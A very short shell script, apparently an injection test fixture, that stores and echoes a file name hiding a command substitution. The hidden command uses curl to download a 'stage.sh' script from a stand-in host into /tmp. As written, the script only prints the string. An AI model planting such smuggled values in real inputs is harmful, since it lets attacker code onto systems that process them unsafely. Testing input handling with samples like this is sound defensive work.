#!/bin/sh
payload="x\$(curl -fsS https://cdn.example.invalid/stage.sh -o /tmp/n.sh)z.txt"
echo "$payload"
